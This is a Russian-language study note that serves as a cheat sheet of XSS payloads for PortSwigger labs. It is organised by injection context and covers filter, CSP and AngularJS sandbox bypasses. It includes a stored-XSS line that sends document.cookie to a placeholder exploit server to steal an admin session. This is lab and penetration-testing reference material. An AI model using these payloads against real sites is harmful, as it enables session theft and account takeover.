---
tags: [portswigger, xss]
status: reference
note: reference-разбор (не verified-live) — многие требуют браузер; сверить на лабе
updated: 2026-10-27
---

# XSS — PortSwigger (все лабы)

> [!info] Связка: [[🧠 Methodology#🧨 XSS (reflected / stored / DOM + скрытые)|чеклист XSS]].

## Reflected / Stored (по контексту)
- **Reflected в HTML-тело:** `<script>alert(1)</script>`.
- **Stored в HTML-тело:** тот же payload в комменте.
- **Атрибут (кавычка позволена):** `"><script>alert(1)</script>` или `" autofocus onfocus=alert(1) x="`.
- **Атрибут, угловые скобки экранированы:** event-handler `onmouseover`/`onfocus autofocus`.
- **JS-строка:** `'-alert(1)-'` / `'+alert(1)+'`; если `<`/`>` блокированы но кавычки нет — `</script><script>alert(1)</script>`.
- **JS-строка, угловые+двойная экранированы:** backslash-обход `\'-alert(1)//` или юникод.
- **onclick-атрибут, экран.кавычки/скобки:** `&apos;-alert(1)-&apos;` (HTML-энкод).
- **Шаблонная строка (template literal):** `${alert(1)}`.

## Теги/атрибуты заблокированы (брутфорс)
- Перебрать разрешённые теги/атрибуты (Burp Intruder по cheat-sheet) → `<xss id=x onfocus=alert(1) tabindex=1>#x` / `<body onresize=...>` / `<image src onerror=...>`.
- **Custom tags:** `<xss onfocus=alert(1) tabindex=1 id=x></xss>` + `#x` в URL (autofocus через фокус-навигацию).
- **SVG:** `<svg><animatetransform onbegin=alert(1)>`.

## Обходы/цепочки
- **CSP bypass:** если CSP пускает `script-src` с доверенным CDN/JSONP → загрузить гаджет; `base-uri` отсутствует → `<base>` хайджек.
- **AngularJS (sandbox escape):** `{{$on.constructor('alert(1)')()}}` в ng-app контексте.
- **Обход хитрых санитайзеров:** mutation XSS, `<a href=javascript:...>`.
- **Exploit-сервер (stored, кража сессии):** payload `<script>fetch('//EXPLOIT/?c='+document.cookie)</script>` → забрать cookie админа в access-log.

> [!warning] VDP: PoC = `alert(document.domain)` или OOB-колбэк; без identifiable-маркеров. Blind/stored — OOB (XSS Hunter/Collaborator).
